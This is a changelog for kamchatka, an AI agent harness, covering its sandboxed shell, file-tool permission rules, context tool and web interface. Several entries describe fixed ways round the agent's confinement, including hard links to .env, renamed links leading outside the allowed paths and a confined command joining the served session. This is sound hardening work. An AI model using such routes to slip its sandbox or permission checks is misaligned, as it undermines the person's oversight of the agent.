    pinned. It says what `elide` and `exclude` do to one of the model's own turns, what `revise`
    may rewrite, what one `undo` step is, what a walk past the 16 kept changes does, and that a
    new change clears `redo`.
  - `fs` names the working directory. It says which paths `glob` and `grep` skip without a word
    and which they count, what their answers look like, and how many results one call returns.
    It says `edit` changes nothing when `old` occurs nowhere or more than once.
  - `fs` says a glob pattern is matched against paths relative to the working directory, not to
    `path`. It says `grep`'s context lines do not count towards the cap, and what `read` does at
    the output limit, past the end of a file, and on a file that is not text.
  - `fork` says plainly what a copy sees, including a `context` change made earlier in the same
    turn. It says the copy has the system instructions and no tools, and that its reasoning
    comes back after its answer.
  - `shell` says how its answer is laid out and that the output limit cuts from the end. Its
    confinement is described in separate sentences. It says the network question is asked per
    command, and that the person can let commands through for the rest of the session.
  - `log` says what its opening count counts, which records `ids` matches, and what `whole`
    changes. `setup` says what the compactor and the projector are, and what a tool's declared
    capabilities are.

- **The permissions tab says who asks before writing in the working directory.** While `fs:write`
  is `ask`, the directory is `read-write` for the shell, but the file tools still ask before each
  write. The line now says so: `the shell writes freely; the file tools ask`. Before, `read-write`
  next to `set by fs:write` looked like the rule had allowed writing.

- **The documentation leads with a local server.** The examples in the READMEs, `RUNNING.md` and
  `--help` point at a llama-server on this machine and use model names that are not tied to one
  service. OpenRouter is still supported and documented, as one hosted service among others.

### removed

- **The `context` tool has no `redo`.** `undo` still walks back the model's own changes. A model
  that wants an undone change back can make it again, so `redo` was not worth its place in the
  schema, which goes out with every request. Snapshots that still hold a list of undone changes
  load as before; the list is ignored. The person's own `/redo` and `U` are unchanged.
- **`undo` has no `steps`.** Each call takes back one change, the most recent one not yet undone,
  and `steps` is refused like any other argument it does not take. `steps` went up to 64, while
  only the last 16 changes are kept.

### fixed

- **The `context` tool no longer tells the model its reasoning is never sent back.** `look` and
  `note` said so outright, which is wrong with `--send-reasoning` and for Anthropic's and Gemini's
  thinking. They now say it may not be. The answers to `revise` and `revise_reasoning` used to
  send the model to "the trace", a tab only the person has; they now name `log` with the item's
  number, where `log:read` is allowed.
- **The `--web` page's context view shows the whole of a reply.** Opening an assistant turn that
  was only tool calls showed an empty box, although the row counted it at hundreds of tokens: the
  box held the turn's text, and its calls and reasoning are kept beside the text. A reply now shows
  its reasoning above its text, in a box of its own that can be edited, marked when it is not sent
  back to the model, and its calls below. A turn with no text shows no empty box. A turn recorded
  as ordered blocks, and a file, show what the terminal's "as stored" page shows.
- **`/limit` lines its figures up whatever the subjects are called.** The subject column had a
  fixed width, and a name longer than it, such as `context:revise_reasoning`, pushed its figure out
  of line with the rest.
- **The `--web` page streams the model's thinking.** It used to stream only the answer, so while a
  model was thinking the page showed nothing but the dot in the corner until the response was
  done. That looked like a model that had stopped, and a model repeating itself in its thinking
  could not be seen until the turn ended. Thinking now arrives as it is generated, in the dim
  italic line the finished turn draws it in. The page also no longer scrolls to the bottom on
  every fragment when you have scrolled up to read.

- **A tool result on the chat tab is cut by length as well as by lines.** Each of the six lines
  kept is cut at 240 characters, with a `…`. An MCP server's result is JSON on one line, and a web
  search's filled the screen under a limit that only counted lines. A JSON result is no longer
  written out whole on every frame to find its first line.
- **An emoji the terminal draws wider than expected no longer shifts the screen.** A glyph that
  `unicode-width` counts as one column and a terminal draws as two - a bare `🌶`, a private-use
  icon - pushed the rest of its row a column right, and the row's end wrapped onto the next row's
  left border until the window was redrawn. The cursor is now moved to its proper place after
  every such glyph, so at worst the glyph overlaps the cell next to it.
- **A long round of tool calls no longer stops at the context limit.** When one turn filled the
  context by itself and there was no older exchange left to remove, the compactor took nothing,
  and the turn ended on a request too long to send. Now, once the context is past the
  `--compact-context-at` threshold, the turn's oldest tool results are replaced by placeholders
  until it is down to the target, and the model keeps working. The results from the model's latest
  step are kept, because it is still working from them. The full notice and the screen's "context
  is full" line now say that this is what is left.

- **`/compact` finds something to take.** The automatic pass before each request already takes
  everything it may from earlier exchanges, so all `/compact` had left was the last exchange, and
  it left that alone as a turn in progress. It found nothing every time, even right after a request
  refused for its length. No turn is running when it is typed, so it now treats the last turn as
  finished: the results the model read in it are replaced by placeholders. While the request is
  over the limit, it also takes results the model never read, such as a file too big to send,
  which nothing could take before. Their placeholder says they went because the request would not
  fit, not that they were read. The automatic pass is unchanged.

### security

- **The binaries are built with `url` 2.5.9.** In 2.5.8, `Url::origin()` could overflow the stack
  on a URL with many nested `blob:` prefixes (RUSTSEC-2026-0592). Nothing here calls it; `url`
  comes in through `reqwest`.

## [0.23.1] - 2026-11-11

### added

- **The permissions tab lists the sandbox, under the rules, and each list has a heading.** The
  rules are headed `the rules` and the sandbox `the sandbox`, on the tab, on the `/permissions`
  page and on the `--web` page. The sandbox used to be one line along the bottom,
  `shell: confined, network gated`, and the paths it is made of were only in the model's tool
  description. Its heading now says whether it holds the shell - `confined`, `partly confined` or
  `unconfined`, with what the kernel left out or why the sandbox would not start under it - and
  its parts are listed under what they are about, each on its own scale: **files** are
  `read-write` or `read-only` (the working directory; `sandbox-write`, `sandbox-read`, `shell-read`
  and `shell-devices`, named after the `kamchatka.json` keys that set them; and the temporary
  directory), the
  **network** is `open`, `asks` or `blocked` (connections, and the ports a served session closes),
  and the **environment** lists the variables a command is not handed. That word replaces the
  answer of the rule behind a part, which is named after the line. <kbd>enter</kbd> lists the
  paths in a part. The parts describe the sandbox a command started now would get, so a denied
  `fs:write` shows the working directory and the `--sandbox-write` paths as read-only. The line
  along the bottom says whether the shell is confined only where there is no sandbox listed, under
  `--no-sandbox`. The sandbox is read, not set: a part a rule decides names the rule -
  `fs:write`, `net:reach` - and that rule's row is where it changes. `/permissions`
  without a screen lists every part in full. `App::sandbox_view` gives the sandbox, and
  `sandbox::Roots` is what it is read from.
- **`s` on the permissions tab lists what the policy asks about.** The subjects nobody has decided
  were a count along the bottom, `13 more it will ask about`, with no way to see which. `s` lists
  them among the rules as `ask` rows, where the rule keys decide them in advance, and hides them
  again; the bottom line says `s shows the 13 it asks about`. It names only the keys the picked
  line takes, too: the rule keys on a rule, `enter` on a part of the sandbox with paths to list,
  and nothing on one without. A rule key that would leave a row's answer as it is - `r` on a row
  already asked about, `a` on one already allowed - does nothing, rather than recording a rule and
  saying so for no change.
- **The `--web` page lists what the policy asks about, too.** A `toggle` button at the right-hand
  end of the line along the bottom shows the `ask` rows among the rules and hides them again, as
  `s` does on the tab; the line says `listing the 13 it asks about` while they are shown. A served
  session sends every row for it as `Attached::all_permissions`, beside the decided ones in
  `Attached::permissions`; it is empty from a session older than the field, and the page shows no
  toggle then.
- **A served session sends its sandbox, and the web page draws it.** `Attached::sandbox` carries it
  as a `Sandboxing`, with its parts as `Sandboxed` rows; it is `None` from a session older than the
  field. The `--web` page lists it under the rules, each part's paths folded until opened.
- **An OpenRouter `:batch` model can be used.** `-m` or `/model` with one sent every request to
  chat completions, which refuses it with a 404 that read as a wrong address. It is now asked
  through OpenRouter's Batch API, which answers at half the price within a day rather than at
  once; the session says which batch it is waiting for and when its state changes.

### changed

- Requires `nachalnik` 0.11.1, `nachalnik-mcp` 0.12.1 and `nachalnik-providers` 0.11.1, released
  beside it. Nothing here uses new API from them; an OpenRouter `:batch` model works only with the
  providers' Batch API, and the bridge requires an `rmcp` past RUSTSEC-2026-0462.
- **A `grep` or `glob` path that is not there says where a pattern or a list goes.** A path
  holding `*`, `?`, `[` or `{` is told that a pattern of names goes in `pattern` for `glob` and in
  `glob` for `grep`, and one holding commas that `path` names one directory or file. Told only that
  the path was not there, a model tried other spellings of the same mistake.
- **The `--web` page draws the verdicts in the terminal's colours.** `allow` was blue and `ask`
  brown, where the permissions tab has them green and yellow; they are now green, yellow and red on
  both, and a row's pressed `ask` is yellow rather than grey.

### fixed

- **`log` refuses an action it does not have the way the other tools do.** An argument run into
  the action - `read<arg_key>whole` - was refused with only "there is no `read<arg_key>whole`"; it
  now says it is `read` with something after it, and to send `action` as `read` alone, as
  `context`, `fork` and `setup` say it.
- **`-r` holds the log beside a snapshot to the same rule as the snapshot.** A number in the log
  past the snapshot - an item or permission identifier with no room after it - was read in after
  the snapshot was checked, and the next one after it overflowed: a panic in a debug build and a
  wrapped identifier in a release one. The log is read in first now, so such a session is refused
  with the snapshot's own reason.
- **A `/models` listing or a compaction pass that panics says what it said.** It was reported as
  "the compaction pass failed before it came back" and nothing more, though a turn that panics
  says why; it now ends with the panic's message.
- **A headless run with `--rate-shell-commands` no longer pays for ratings nobody sees.** It sent
  every shell command its rules would ask about to the advisor, though a headless run answers its
  questions with `--on-ask` and prints no rating. A run nobody is attached to still checks the
  advisor's settings at startup, then says on standard error that it will not use it. A served
  session, which a client can draw ratings for, still rates.
- **The `context` tool keeps only its last 16 changes to undo.** Each change it made was kept with
  the items as they were, old content included, and the whole list went into the snapshot at the
  end of every turn, so a session that revised large items many times wrote every old version
  again each turn. It now keeps as many as the kernel's own undo, and `undo`'s description says so.
- **A confined command's `$TMPDIR` is named with a random part beside the pid.** It was named
  after the pid and a counter, and a directory of that name that already belonged to the same
  account was removed and made again. Two sessions in different pid namespaces sharing `/tmp`, such
  as two containers, can have the same pid at once, and one could then remove the other's directory
  while a command was using it.
- **A shell call stopped part-way kills the confined command before removing its `$TMPDIR`.** The
  temporary directory was removed first and the sandbox dropped after, so a command still writing
  could put a file back between the emptying and the removal, and the directory stayed in `/tmp`.
- **A session record that fails to start leaves no file behind.** The log's name was claimed
  first, and a start that then failed - a full disk, a snapshot that would not write - left the
  empty log in the temporary directory, and the record at the end of the run went under a `-2`
  name beside it. Both files are now removed, as `/save` already removes a claim it could not fill.
- **`/stop` while a `/model` or `/endpoint` switch settles says the switch is out.** It is the one
  line not held behind a switch, and it answered "nothing is running" about a session with the
  switch's requests still out. It now says the switch finishes on its own.
- **`fs` looks for a file's other names only in what the session reaches.** A `--sandbox-read` or
  `--sandbox-write` path renamed away with a link left at its name - which a confined command can
  do beside a path it may write - was followed by the walk for a file's hard links, which listed
  directories outside the reach and named a file found there in the refusal. Such a path is now
  left out of the walk, as every `fs` call already leaves it out.
- **`--max-spend-tokens` says when a stop leaves the shell advisor's cost uncounted.** A `ctrl+c`
  while the advisor was being asked gave up on the request, which may already have been billed,
  and counted nothing for it without a word. It is said, once, as an answer with no usage is.
- **A refusal's note names a `$TMPDIR` only where the command was given one.** When no temporary
  directory could be made for a command it runs without `TMPDIR`, but the note told the model it
  had one, read-write.
- **A note about refusals for several reasons keeps the read-only hedge.** Said for one path held
  for reading, the note says a refusal there is the confinement only if it was a write; said beside
  a path out of reach, it called every refusal the confinement, a read at the readable path too.
- **A sandboxed command refused another process's `/proc` entry is told that was the sandbox.**
  `/proc` is readable as a whole, so a refusal naming `/proc/PID/environ` was taken for the file's
  own permissions and the note saying it was the boundary was left out, for the one refusal
  SECURITY.md names.
- **`KAMCHATKA_SYSTEM1_MODEL` set to nothing is refused at startup, as one not set is.** Taken as
  a model with no name, it passed the check that the model is served and every question was then
  refused.
- **`--rate-shell-commands`' refusals no longer print a password from an address.** Refusing to
  start for want of a key, they named the session's or the advisor's base URL as given, so a
  `user:password@` in it went to standard error. They now name it as every other line does.
- **`--check` fails when its report cannot be written.** Each line went out with its error
  dropped, so a clean session left with status 0 having said nothing, and a broken one's findings
  were lost.
- **A settings file beside `--connect` is refused by name.** The file was read first, and one
  saying `on-ask: leave` was refused as something only `--connect` can do, on a run that was
  `--connect`.
- **`--check` reads the session `/load` would open from a path that is only a suffix.** `--check
  .jsonl` read the dotfiles `.jsonl` and `.json`, while `/load .jsonl` opens `session.json`.
- **`context look` says that `whole` reads nothing beside a `select`.** A class is listed rather
  than read, and the flag was passed over without a word, so a model took the rows for the
  contents it asked for. The answer now says to name the items by `ids` to read them entire.
- **A fork sends what its session sends under `--send-oversized-requests`.** A fork was built
  with the default configuration, so it refused every request the counter called too large while
  the session it was forked from sent its own, and it has no compactor to make room.
- **`log` with `since` at the largest number no longer overflows.** In a resumed session it
  panicked a debug build and, in a release one, wrapped round and said records were skipped that
  were not.
- **`setup policy` names no budget against a context limit of `0`.** An endpoint that does not
  know its limit says `0`, which `setup model` and `context` already read as no limit, but `policy`
  said the model was measured against 0 tokens.
- **`/attach` and `-f` refuse a file swapped for a pipe after it was checked.** The file was asked
  what it was by its path and then opened by its path again, so a pipe put in its place in between
  was opened, and the open waited for a writer. It is now opened without waiting and the open file
  is checked, and a file that passes is read as any other is, waiting for its bytes.
- **A failed turn no longer stands in for a later turn that a signal or `/quit` stopped.** A
  headless or served run left while its turn was running, after an earlier turn had failed,
  reported that the last turn failed. The turn that was running is now the one reported.
- **A served session refuses a client while a confined command is being started.** sandlock lets
  a command run before it hands back what names its process groups, so a command that reached a
  served socket at once was not yet known as one, and was let in. While a command is between the
  two, every client is taken for a command's.

### security

- **`rustix` is required at 1.1.6 or later**, the first whose xattr functions do not mark unwritten
  bytes as initialized when given an empty buffer (RUSTSEC-2026-0486). Nothing here calls them, but
  the floor of 1.1.3 let a build resolve to an affected version and `cargo deny` refuse it. The
  binaries are built with 1.1.6.

## [0.23.0] - 2026-11-05

### breaking

- **`sandbox::SESSION_FLAG` is gone, and `--confine-and-run` takes no `--in-a-session`.** It
  marked a command a session had confined by running this program again, which left signals to
  the session's own layer. A session now runs its commands under sandlock from its own process, so
  nothing wrote it, and `--confine-and-run` always scopes the command's signals to what it started.
  `Sandbox::argv` no longer writes it, and `Sandbox::from_argv` no longer reads past it.
- **The `gate` module is gone, and so are `Network::NoTcp`, `Shell::confiner`, and `sandbox`'s
  `confine`, `confine_saying`, `confines_tcp`, `confines_unix_sockets` and `scratch_for`.** They
  confined a command by running this program again, under a Landlock ruleset and a network filter
  of its own. Sandlock does both now, from the session's own process (`changed`, below):
  `Sandbox::sandlock` builds a command's sandbox, `sandbox::command` the command run in it, and
  `scratch_path` and `make_scratch` its temporary directory. A network the sandbox refuses is
  `Shut` on every kernel it starts on, so nothing is left that refuses TCP alone.
  `sandbox::available` takes no program, since it runs nothing but `true`. `Shell` has a
  `confined` field where `confiner` was, so code that builds one must set it: `true` where
  `sandbox::available` said a sandbox starts.
- **`--sandbox-devices` is `--shell-devices`**, flag and settings-file key together, with no alias;
  the old name is refused until it is updated. `Args` and `Settings` have `shell_devices` in place
  of `sandbox_devices`. It sits beside the new `shell-read` (below), and the `shell-` in front says
  that only `shell` uses the list.
- **`Sandbox`, `Shell`, `Reach` and `Setup` have a `shell_readable` field**, the `shell-read`
  paths, so code that builds one must set it: `sandbox::SYSTEM` for what `shell` read before, with
  `/run` narrowed to `/run/systemd/resolve`. `--confine-and-run` takes the list after the
  `--sandbox-read` paths, as a count and the paths, so a script that spelled its arguments out
  needs one more list.
- **`App::widened` is gone.** It said why a question was about everything a tool does, for a call
  that named no operation. Such a call to this program's tools is now refused before anybody is
  asked, so there is no question for it to explain.
- **`Command::Attach` has a new field, `relaying`**, so code that builds one must set it: `None`
  for anything but a relay. On the wire the field is optional, so older clients and sessions still
  talk to newer ones.
- **`Tracing::gap`, `Traced::after_a_person` and `Traced::at` are gone.** The trace no longer
  shows the time since the line above, so nothing set or read them. `Traced::wall` and
  `Tracing::at` still say when each line happened. On the wire `gap` is simply not sent, and an
  older client reads its absence as `None`.
- **`--leave-running` is gone**, and with it `Setup::leave_running` and the second argument of
  `stragglers_at_end`. A sandbox's processes end when `kamchatka` does, so under the sandbox there
  was nothing left running to leave, though the end of the session said there was. What a command
  left running is stopped and named when the session ends, as it was without the flag.

- **The remote protocol is version 2, and a client that names version 1 is refused.** A session
  carries nachalnik's log records as they are, and in log format 2 a request's items are written
  as runs, which a version-1 build cannot read. Such a client is told to update. A client that
  names no version, one written by hand, is still served.
- **Sessions are recorded in nachalnik's log format 2, which an older build will not resume.**
  `kamchatka -r` from a build before this one refuses a session recorded now, saying it is
  written in a later format. This build resumes sessions recorded in format 1.

### added

- **`--shell-read`, and `shell-read` in a settings file: the paths a shell command reads and `fs`
  does not.** They were a fixed list in the code. The shipped `kamchatka.json` now spells them out,
  and the list replaces the default rather than adding to it, as `shell-devices` does. A leading
  `~` is the home directory, as in `sandbox-read`. A path beneath the working directory, or beneath
  another path the tools reach, is left out of the ruleset. A command can read it anyway, and
  leaving it out means a link a command puts there is not followed. An empty list is warned about at startup, since a command then
  finds no program unless `sandbox-read` holds one.
- **The trace names a browser tab by the browser's address**: "192.168.1.7:51234 (web UI)". The
  session sees only the `--web` relay's own connection, so the relay sends the browser's
  address in the attach, as `relaying`. The session believes it only from its own relay, which it
  recognises by the connection. From any other client the field is ignored, and the client is named
  by the address the session sees.
- **`/exclude 10-15` takes items 10 to 15, both included**, and so do `/pin` and `/restore`, and
  the model's `context` tool where it takes a `select`.
- **`alt+tab` opens the next tab**, as `ctrl+t` does. Plain `tab` still moves the keys between the
  prompt and whatever else on the screen wants them.
- **`s` at a permission question drops every call waiting and ends the turn**, and so does
  `/stop`, which before only said to deny the question. `d` drops the calls too, but then sends
  the model a request, and it often asks for more calls. After `s` nothing is sent until your
  next message, which carries the reason the calls were dropped. The web page has a `stop` button
  beside `deny` for it.
- **`introspect::build`** builds the four introspection tools the way `install` does, but hands
  them back instead of registering them, for a caller that offers only some of them.

### fixed

- **`context` with `look` and `ids` shows the calls an assistant turn made.** A turn kept with its
  calls beside its text read back as an empty `content`, though its row said `[1 call(s)]`. Each
  call is now listed with its arguments and the items that answered it, or `no result yet`.
- **A kind written after `all:` is told the selector for it.** `all:` takes where items came from,
  so `all:assistant_messages` matched nothing and the refusal said only that. It now names
  `kind:assistant_message`, and the same for `user_message` and `reference`, with or without the
  `all:`.
- **The terminal keeps the lines a model broke.** Markdown joins a paragraph's lines with a space,
  so an answer written a line at a time (a greentext's `>` lines, a poem, an address) was drawn as
  one long line, while the web page drew a row per line. Each line break inside a paragraph is now
  drawn as one, as on the web page.
- **`fs` refuses a hard link to a file a path rule covers.** A rule matches the name a tool is
  given, and a hard link has no target to follow, so `notes.txt` sharing `.env`'s file was read,
  searched and written as an ordinary file. For a file with more than one link, `fs` now looks for
  its other names in the directories the session reaches and refuses it, naming the other one, as
  it does a symlink to it; `grep` and `glob` skip it and count it. This walks those directories
  once per call, and only for a file with more than one link while a rule other than `allow` is
  set. A name outside those directories isn't looked for, so a hard link somebody made inside them
  to a file outside them is still read under its inside name.
- **A command's temporary directory is removed even when the command shut a directory in it.**
  A `chmod 000` on a directory inside left the whole temporary directory behind, with whatever was
  written to it. Each directory is opened up before it is emptied, relative to one already held
  and never through a symlink, so something the command left running cannot point the removal
  elsewhere.
- **A tool left off the `tools` list in a settings file is never offered.** Every built-in tool was
  registered and the ones not on the list were taken off again after the rules were recorded, so
  the trace opened with `tools.changed` offering `fs` and `shell` to a session told not to have
  them. They now go straight to the shelf, where `/tools toggle` still reaches them.
- **A note or revision left out of a fork with `without` is left out of the call that wrote it.**
  The item was taken out of the copy, but the `context` call that wrote it kept the text as its
  `content`, so a copy asked "without my note" could read the note anyway. The copy now gets that
  call with its `content` replaced by "(left out of this fork)".
- **`setup` with `model` names who wrote a resumed session's inherited turns, where the record that
  came with the snapshot says.** It said "nothing in a turn records which" either way, while the
  carried `log` named the model for each of them. It now says which model wrote which items, and
  whether that is the model running now; without a carried record it says no record came with the
  snapshot.
- **`session.finished` reads "the session ended; anything after this is a resume of it"** in the
  trace and the `log` tool. It said "nothing more will be recorded", which the next record of a
  resumed session's log contradicted.
- **A call refused because nobody is here to answer says the refusal lasts the run.** It said "this
  run refuses it", and the runtime went on to call that "a standing rule", though the rule only
  asks. It now says the run refuses this call and every other call that rule asks about for as
  long as it lasts, which is what happens.
- **The permissions tables say when an action needs several of their rows.** `undo` and `redo`
  are listed under `context:move`, `context:note`, `context:pin` and `context:revise`, and need all
  four. A model read the allowed `context:move` row as allowing `undo` while `context:revise` was
  refused. `setup`'s table now ends with a line naming each such action and the rows it needs, and
  `/permissions` says the same once one of those rows has been decided. The permissions tab and
  the web page do not, and GUIDE.md says it instead. It is worked out from what the tools say their actions need, by
  `Careful::needed_together`, and reaches clients as `Attached::together`.
- **A run under `--no-record` ends with "the session was not written when it ended", not "nothing
  was written".** A `/save` typed during the run still writes its files, and the old line denied
  it. `/restart` says the same in its own line.
- **`context`'s `look` says the turn the model is in is not going yet, rather than why the
  projector dropped it.** The turn whose calls are still running is out of the request until they
  have their results, and `look` gave the projector's reason, "an assistant turn with no content and
  no answered calls". A model asked about its context took it for something gone wrong.
- **`context` tells the model when tokens are held back because a call of its own has no result
  yet.** `budget` listed every other reason and said the rest were excluded "which you set", and
  `request` said a call was dropped because "its result is not in the projection" without saying
  that the call was the one being made. A model asked to look for contradictions reported both: it
  was told it had excluded something it had not, and it could not tell which call was dropped.
- **The projector is named `LinearProjector (reasoning not sent back)`, not `LinearProjector (no
  reasoning)`**, in `/seams`, the trace and what `setup` tells the model. A model's reasoning is
  still shown as it arrives; the name is about whether it goes back to the model in the next
  request, which `--api chat-completions` does not do by default. A model read the old name and
  said it had no reasoning while it reasoned at length.
- **The web page shows what the session said while it was disconnected.** A phone drops the page's
  connection when its screen is off, and on reconnecting the page was sent the records it missed,
  but not the session's own lines, which are in no record. So "the turn paused after 8 requests;
  /continue to carry on" could be missing until the page was reloaded. The page now redraws the
  chat from the session once it has reconnected, and when it has fallen behind.
- **The web page on a phone puts a new line in the prompt.** Enter sent the line and shift+enter
  broke it, but a phone's keyboard has no shift to hold with enter, so a message there could only
  ever be one line. On a touch screen enter now breaks the line and the **send** button sends it;
  with a mouse, enter still sends, as in the terminal.
- **`context:*` is the whole `context` domain, as `context` is.** It holds a `*`, so it was read as a
  path rule matching files named `context:...`: it granted nothing about `context`, and the
  permissions tab listed the `fs` tools as what it covered. This applies to any `<domain>:*`, in a
  flag or a settings file.

- **A message too long for a client to read is reported as missed after a lag too.** When a
  client falls behind on a served session's messages, the session sends it the current state
  again: the model, any network question, whether it is busy. Those messages skipped the size
  check every other message gets, so one over the 32 MB a client reads in a line would have closed
  the connection. It is now reported as one missed message, as it is the first time it is sent.

### changed

- Requires `nachalnik` 0.11, `nachalnik-mcp` 0.12 and `nachalnik-providers` 0.11. The runtime's
  `ContextIds` is how a request's items are held and logged, `Tool::malformed` is how a call the
  tools cannot run is refused before anybody is asked, and `Selector::Range` is the range a
  selector names; the bridge and the providers are the ones released beside it.
- **`context` with `look` lists at most the 100 most recent items**, as `fs` with `glob` lists at
  most 200 paths. The header still counts and prices every item, and a line above the table says
  how many were left out and names a range that lists them. A long session's listing grew with
  every item: one of 362 items was 13,115 tokens. A `select` is capped the same way, with the
  numbers of the ones left out rather than a range, which would list items outside the class, and
  the line under it says that a change naming it takes all of them, listed or not.
- **Ten wrong `--web` keys close the page for a minute, not a hundred.** A person mistypes the key
  a few times at most, and a device guessing at it now needs about 400 years for even odds rather
  than 40.
- **A shell command reads only `/run/systemd/resolve` of `/run`, unless `shell-read` names more.**
  The rest holds the person's running session: the session bus, the compositor and the container
  daemon, any USB drive under `/run/media`, who is logged in. `/run/systemd/resolve` stays because
  Ubuntu, Fedora and Debian make `/etc/resolv.conf` a link into it. Where `/etc/resolv.conf` leads
  anywhere else no granted path covers, startup says so and names the directory to add, since
  commands there can no longer look up host names. A shell-command permission error lists the
  `shell-read` paths one by one, where it said "the system directories".
- **A call this program's tools cannot run is refused without asking you.** A call that names no
  operation, one the tool does not have, or an argument it does not take is answered with what is
  wrong with it, and nobody is asked. Before, `fs` called with no `action` was put to you as needing
  `fs:read` and `fs:write`, and the model was told the call was malformed only after you allowed
  it. A `shell` call with no `cmd` and a `log` call with arguments it cannot read are refused the
  same way. The refusal says what the call held instead of an `action`, and when the `action` is
  an operation with the next argument written into it, which operation that is.
- **A `call` written as text that is not JSON says where it stops being JSON**, and shows that
  part of it, rather than its first 200 characters.
- **The shell runs each command in a [sandlock](https://github.com/multikernel/sandlock)
  sandbox**: a Landlock ruleset, a seccomp filter, and a supervisor in `kamchatka`'s own process.
  It used to run itself again with `--confine-and-run`, under a ruleset and a network filter of its
  own. What is different for you:
  - the network is held at every connection and datagram to an internet address, on every kernel
    the sandbox starts on. A refused network now refuses TCP on kernels older than 6.7, and UDP on
    kernels the old filter could not be installed on;
  - a unix socket can be reached only where a command may write, on every kernel rather than from
    Linux 7.1. From 7.1 the command connects to the socket itself. Below 7.1 `kamchatka` makes the
    connection, so the other end sees `kamchatka`'s credentials. A datagram sent to a named socket
    is sent from `kamchatka` on every kernel. A path relative to the command's directory is
    followed from there either way;
  - stopping a call stops everything the command started, a process that left with `setsid`
    included;
  - sockets of every family but unix, inet and netlink are refused;
  - a confined shell is always `network gated` on the permissions tab: the sandbox and the gate
    start together or not at all;
  - a command's sandbox is not registered with sandlock, so `sandlock ps` does not list it, and no
    other process of yours can find it there to read its rules or stop it.
  `kamchatka` needs no sandlock installed: the sandbox is the `sandlock-core` crate, built in.
  `--confine-and-run` is still there for confining a command by hand. It passes on the caller's
  environment as it is, API keys included, as `bwrap` does; the `shell` tool still removes them.
- **RUNNING.md says which commands are asked about by name** where the network cannot be gated
  (`--no-sandbox`, or a kernel the sandbox does not start on). It said "a short list of programs",
  so nobody could tell that `git` and `cargo` are asked about and `python3 fetch.py` is not.
- **The guide says how rules combine in two steps.** Within a domain, an operation's answer counts
  over the domain's, and a deny wins at either level. Across the rules a call is judged by (its
  operation, the path rules matching its path, its server), the strictest answer wins, so
  `--auto-allow '*.rs'` on its own still asks before reading `main.rs`. It said "the most specific
  rule with an answer decides", which reads the other way. RUNNING.md says that an allow another
  path rule would overrule, such as `.env` beside `.env*`, stops the program from starting; it said
  the allow "is refused too".
- **`/copy` from the web page puts the text on the browser's clipboard, and `/copy` from
  `--connect` on the clipboard of the terminal it runs in.** Both used to say "was not copied" and
  point at `?N`, which only `--connect` understands. The session sends the text to the client that
  asked, in a new `Message::Copy`. Where a browser only copies straight after a click, the page
  shows a button to click. An older `--connect` reads `Message::Copy` as a message it does not know
  and counts it as an answer, so after a `/copy` it may detach a moment before the real answer when
  its input closes; nothing it would have printed is lost.
- **Every row on the permissions tab names the actions it lets run.** `context` listed its
  operations, `context:move, context:note, ...`, while `fs:read` listed actions, `fs: read, glob,
  grep`. Now `context` lists `context: look, budget, ...`. A tool with one action is shown by its
  name: `log` for `log`, and `shell` for `exec:run`, which showed `exec:run` a second time.
- **The trace says once when the session changes hands, and names a client by where it came
  from.** One client taking over from another was three lines: `client.attached` for the new one,
  `client.replaced` saying "client 1, by client 2; one client at a time is served", and
  `client.left` when the old one's connection closed. Nothing said what the numbers counted. Now it
  is one line, "127.0.0.1:53422, by 127.0.0.1:53430". `client.attached` is said only when nobody had
  the session, and `client.left` only when the client that had it goes. A connection that never
  attaches is not on the trace. A TCP client is named by its address and port, and a client on a
  unix socket by its process ID. The lines no longer say that one client is served at a time or that the
  session carries on, since RUNNING.md says both.
- **The date on the trace tab is a rule across the whole pane**, `──── 2026-10-21 ─────…`. It was
  a short line starting at the left edge, which looked like a row that had lost its columns.
- **The guide lists every domain and its operations, and how a rule is spelled**: a whole domain,
  one operation, a path rule, or a server, which has settings of its own.
- **The keys for the tabs are in the first line of a new session, not along the bottom of the chat
  tab.** The bottom of the chat tab listed `alt+1` to `alt+4` all the time. It is now empty unless
  the conversation is scrolled back. The first line names `ctrl+t`, `alt+tab` and `alt+1` to
  `alt+4`, and F1 lists them as before.
- **A served session greets the screen too**, `--web` included. The first line was said into the
  conversation, which every client reads, so a served session left it out to keep it from browsers
  that have none of these keys. It is now drawn by the screen alone and sent to no client.
  `ctrl+l` clears it with the other notes.
- **Where a session serves, and the warning that the page is reachable from the local network, are
  on the screen only**, sent to no browser and no `--connect` client. Both were the first lines on
  every browser tab. They are for whoever started the program: a client knows where it
  connected, and cannot change who else can. A run with no screen prints both, as before.
- **`policy.ruled` and `policy.changed` are yellow on the trace tab**, as `permission.` rows are.
- **The web page's trace view uses the trace tab's colours**: failures red, tool events cyan, and
  permission and policy events yellow.
- **The web page no longer shows a command typed into it.** It stayed in the chat until `/cleanup`,
  while the terminal never shows one. What the command says back is still shown.
- **`/web` has no empty line between the QR code and the text under it.** The code's own white
  border already separates them.

- **A session draws its screen before asking the endpoint about the model.** The context limit,
  what the model takes and whether it is served there were asked before the session was wired, so
  the screen waited a round trip or two. Every `-r` paid it, since a resume names the model the
  record last talked to. The session now asks once it is up, as `/model` does, and the first
  message waits for the answer: a line typed or piped in is held, and a message on the command
  line is sent once the answer is in. `App::look_up_the_model` starts it, `App::settle` waits for
  it, and `Args::provider` no longer asks; the `endpoint` `connect` functions still do.

- **The chat tab draws only the turns on the screen.** A resize, or the first frame of a resumed
  session, used to lay out every turn at the new width, about a third of a second for a thousand
  turns. Now a frame draws what it shows and a few dozen more. The heights of the rest are
  estimated until a frame draws them, so for the first few frames of a long session the scrollbar
  is approximate and the count of lines below has a `~` in front of it. A view scrolled back stays
  on the line it showed while those counts settle, and a page moves half a screen of what is
  shown.

- **A long session holds less than half the memory it did, and writes a much smaller record.**
  The session log kept, for every request, the id of every item the request carried, so it grew
  with the square of the session, in memory and in the record on disk. A session of a thousand
  turns held about 55 MB, now about 24 MB, which is about two and a half times the text in its
  context. See nachalnik's `ContextIds`.

- **The refusal for a call with a shell pipe after it says the pipe is shell.** A model that
  wrote `{"action": "grep", ...} | head -40` was told the text did not parse and shown the object
  to send. In one sweep it then sent the next call the same way more often than not. The refusal
  now also says that what follows the object is shell, and that the tool runs no shell.

### removed

- **The line explaining that a question was about everything a tool does**, on the permission
  panel, in a headless run's prose and in the policy's refusal. It was there for a call that named
  no operation, and such a call is no longer asked about.
- **The trace no longer shows how long after the line above each line arrived**, on the trace tab
  or the web page. The line above was often not the wait anybody was asking about: a client
  replaced, or a question somebody sat reading. Each line still says when it happened, and the
  difference between two of those is the time between them.

## [0.22.0] - 2026-10-21

### breaking

